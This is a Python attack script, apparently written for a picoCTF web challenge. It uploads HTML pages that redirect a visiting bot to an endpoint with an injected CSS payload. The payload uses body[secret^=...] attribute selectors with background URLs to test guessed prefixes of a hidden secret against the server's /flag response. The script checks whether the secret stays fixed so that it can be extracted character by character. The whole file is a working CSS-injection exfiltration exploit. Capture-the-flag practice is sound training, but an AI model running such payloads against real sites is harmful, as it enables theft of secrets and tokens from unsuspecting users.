#!/usr/bin/env python3
"""Quick test: check if binary search works by testing prefixes in sequence"""
import requests, time, urllib.parse
BASE = "https://lonely-island.picoctf.net:61067"
import urllib3; urllib3.disable_warnings()
def log(m): print(f"[{time.strftime('%H:%M:%S')}] {m}", flush=True)

def upload(c):
    s = requests.Session()
    r = s.post(f"{BASE}/upload", files={"file":("f",c,"text/html")}, verify=False, allow_redirects=False, timeout=30)
    l = r.headers.get("Location","")
    return l.split("/")[-1] if l else None

def visit(fid):
    for _ in range(120):
        s = requests.Session()
        r = s.get(f"{BASE}/visit/{fid}", verify=False, timeout=15)
        t = r.text.strip()
        if "visiting" in t: return True
        if "not found" in t: return False
        time.sleep(1)
    return False

def check():
    s = requests.Session()
    r = s.get(f"{BASE}/flag?secret=x", verify=False, timeout=15)
    return r.text.strip()

def test(p):
    css = f"<style>body[secret^=\"{p}\"]{{background:url(/flag?secret=x);}}</style>"
    enc = urllib.parse.quote(css)
    h = f"<html><head><meta http-equiv='refresh' content='0;url=/secret?payload={enc}'></head><body>x</body></html>"
    fid = upload(h)
    if not fid: return None
    if not visit(fid): return None
    time.sleep(15)
    return check()

# Test: two consecutive visits with SAME prefix to verify consistency
log("Test 1: prefix '0'")
r1 = test("0")
log(f"  Result: {r1}")

time.sleep(65)

log("Test 2: prefix '0' again")
r2 = test("0")
log(f"  Result: {r2}")

time.sleep(65)

# Now test prefix "1" - if same secret, should fail (since it starts with "0")
log("Test 3: prefix '1'")
r3 = test("1")
log(f"  Result: {r3}")

log("\nSummary:")
log(f"  '0' x2: {r1} / {r2}")
log(f"  '1':    {r3}")
if r1 == r2 == "nice try" and r3 == "wrong":
    log("=> Secret is STATIC across visits! Binary search WILL work!")
elif r1 == r2 == "nice try" and r3 == "nice try":
    log("=> ERROR: Both '0' and '1' match - impossible unless random!")
elif r1 != r2:
    log("=> Secret CHANGES between visits! Binary search FAILS!")
